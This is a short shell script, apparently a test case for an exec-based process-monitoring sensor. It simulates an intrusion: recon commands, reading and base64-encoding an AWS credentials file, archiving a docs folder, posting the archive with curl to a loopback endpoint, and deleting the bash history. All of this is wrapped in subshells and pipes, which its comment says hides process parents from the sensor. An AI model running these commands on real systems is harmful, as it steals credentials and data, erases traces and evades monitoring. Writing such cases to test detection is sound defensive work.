# The same idea written the way scripts really are: subshells and pipes, so
# most parents fork without exec and are invisible to an exec sensor.
( id; ( hostname; ps aux | head -3 ) )
K=$( ( cat /home/dev/.aws/credentials | base64 -w0 ) )
( cd /home/dev && ( tar cz docs | cat > .c.tgz ) )
( ( curl -s -m 2 --data-binary @/home/dev/.c.tgz http://127.0.0.1:8081/u ) & wait )
( rm -f /home/dev/.bash_history )
